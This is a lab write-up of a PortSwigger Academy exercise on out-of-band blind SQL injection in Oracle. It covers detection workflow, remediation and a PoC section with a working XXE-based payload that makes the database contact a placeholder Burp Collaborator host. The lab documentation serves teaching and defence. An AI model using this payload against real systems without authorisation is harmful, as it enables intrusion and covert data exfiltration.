# Blind SQL Injection with Out-of-Band Interaction

## Vulnerability Overview

**Vulnerability Type:** Blind SQL Injection (Out-of-Band / OOB)  
**Database:** Oracle  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Solved

### Description

The application uses a `TrackingId` cookie for analytics and incorporates its value into a backend SQL query.

The query executes asynchronously and does not affect the application's HTTP response. Consequently, the query result, database errors, and execution time are not reflected in the response.

However, the database can be induced to perform an out-of-band network interaction with an external domain.

The vulnerability was exploited by combining SQL injection with XML External Entity (XXE) processing to trigger a DNS lookup to Burp Collaborator.

## Source & Sink Identification

### Source

The user-controlled `TrackingId` cookie:

```http
Cookie: TrackingId=someRandomValue
```

The cookie value is incorporated into the backend SQL query.

### Sink

The backend SQL query executed by the Oracle database.

The injected SQL expression reaches the database execution context, where Oracle XML processing functions can be abused to trigger an external entity resolution.

## Investigation & Detection Workflow

This section describes how to investigate a potential OOB SQL injection in a real application.

### 1. Identify Potential Injection Points

Start by reviewing requests and identifying inputs that may be used in backend database queries.

Common candidates include:

- URL parameters
- POST body parameters
- Cookies, especially tracking or analytics cookies
- HTTP headers processed by the application

In this lab, the `TrackingId` cookie was the relevant injection point.

### 2. Perform Initial SQL Injection Checks

Before attempting OOB exploitation, perform basic SQL injection testing.

Useful observations include:

- SQL errors after injecting quote characters
- Differences between true and false conditions
- Changes in response content or length
- Changes in response timing

For example, compare the behavior of:

```sql
' AND 1=1--
```

and:

```sql
' AND 1=2--
```

If the application response changes, investigate response-based or Boolean-based blind SQL injection.

If the response remains unchanged, do not immediately conclude that the input is safe.

### 3. Recognize Blind or Asynchronous Behavior

A SQL query may execute successfully without influencing the visible HTTP response.

Possible reasons include:

- The query result is not displayed.
- Database errors are suppressed.
- The query executes asynchronously.
- The application does not depend on the query result.

In this lab, the description explicitly stated that the SQL query executes asynchronously and has no effect on the application's response.

This made response-based techniques ineffective and provided a reason to investigate OOB behavior.

### 4. Determine the Database Technology

OOB payloads are database-specific.

Identify the DBMS using available evidence, such as:

- Error messages
- Application behavior
- Database-specific SQL syntax
- Technology fingerprints from other testing

This lab uses Oracle, so the payload relies on Oracle-specific functions:

```sql
XMLTYPE()
EXTRACTVALUE()
FROM dual
```

Do not blindly reuse an Oracle payload against PostgreSQL, MySQL, or Microsoft SQL Server.

### 5. Prepare an OOB Detection Channel

Generate a unique Burp Collaborator domain.

The domain acts as an external observation point. If the target server attempts to resolve or contact it, Collaborator records the interaction.

Use a unique payload for each test where practical, so that interactions can be associated with the correct request.

### 6. Trigger an External Interaction

Use a database-specific technique to make the SQL query initiate an external DNS or HTTP interaction.

For this lab, Oracle XML external entity processing was used.

Send the modified request and then poll Burp Collaborator.

Because the query executes asynchronously, the interaction may arrive after the HTTP response. Wait briefly and poll again if necessary.

### 7. Confirm the Vulnerability

A successful HTTP response alone is not proof of OOB SQL injection.

The important evidence is an external interaction initiated by the target as a result of the injected payload.

A DNS lookup to the unique Collaborator domain confirmed that the injected SQL expression triggered server-side external entity resolution.

## Vulnerable Code Analysis

The lab does not provide the backend source code. The following is a conceptual representation of the vulnerable query:

```sql
SELECT ...
FROM ...
WHERE tracking_id = '<USER_INPUT>';
```

The application incorporates untrusted cookie data into SQL syntax instead of safely binding it as a parameter.

The asynchronous execution model prevents the query result from influencing the normal HTTP response, creating a blind SQL injection scenario.

## Proof of Concept (PoC)

### Injection Point

```http
TrackingId=INJECT_HERE
```

### Payload

```sql
' UNION SELECT EXTRACTVALUE(
    XMLTYPE(
        '<?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
          <!ENTITY % remote SYSTEM
          "http://BURP-COLLABORATOR-SUBDOMAIN/">
          %remote;
        ]>'
    ),
    '/l'
) FROM dual--
```

Replace `BURP-COLLABORATOR-SUBDOMAIN` with a unique Burp Collaborator payload.

The payload may require URL encoding when inserted into the HTTP cookie.

### Verification

1. Send the modified request.
2. Open the Burp Collaborator tab.
3. Click **Poll now**.
4. Inspect the DNS interaction.
5. Confirm that the interaction corresponds to the injected request.

The observed DNS lookup confirmed the OOB SQL injection.

## Payload Breakdown

| Component | Purpose |
|---|---|
| `'` | Closes the original SQL string |
| `UNION SELECT` | Adds an injected query |
| `XMLTYPE()` | Parses the supplied XML document |
| `EXTRACTVALUE()` | Evaluates an XPath expression |
| `DOCTYPE` | Defines the XML document type |
| External parameter entity | References an external resource |
| `%remote;` | Invokes the declared external entity |
| Collaborator domain | Receives the external interaction |
| `FROM dual` | Oracle dummy table |
| `--` | Comments out the remaining SQL query |

## Attack Flow

1. Identified the `TrackingId` cookie as a potential SQL injection source.
2. Recognized the blind/asynchronous query behavior.
3. Determined that response-based SQL injection techniques could not provide useful feedback.
4. Identified Oracle-specific SQL syntax.
5. Generated a unique Burp Collaborator domain.
6. Injected an Oracle XML external entity payload.
7. Triggered an external DNS lookup.
8. Observed the interaction in Burp Collaborator.
9. Confirmed the OOB SQL injection and solved the lab.

## Impact

Depending on database configuration and network restrictions, OOB SQL injection may allow an attacker to:

- Confirm SQL injection when application responses provide no useful feedback.
- Trigger DNS or HTTP interactions from the database server.
- Extract sensitive database information through external interaction channels.
- Bypass limitations of response-based and time-based detection.

The actual impact depends on database privileges, available functions, and outbound network access.

## Remediation

- Use parameterized queries or prepared statements.
- Never concatenate untrusted cookie values directly into SQL statements.
- Apply appropriate input validation as an additional security layer.
- Restrict unnecessary outbound DNS and HTTP traffic from database servers.
- Disable or restrict unsafe XML external entity processing.
- Apply least-privilege permissions to database accounts.

## Key Learning Points

- Blind SQL injection does not always produce visible response differences.
- An unchanged HTTP response does not prove that an input is safe.
- Asynchronous query execution can make response-based techniques ineffective.
- OOB interaction provides an alternative channel for vulnerability detection.
- Database-specific functions are required to trigger external interactions.
- Burp Collaborator can capture DNS and HTTP interactions initiated by the target.
- A callback confirms external interaction, but further investigation is needed to assess data exposure.
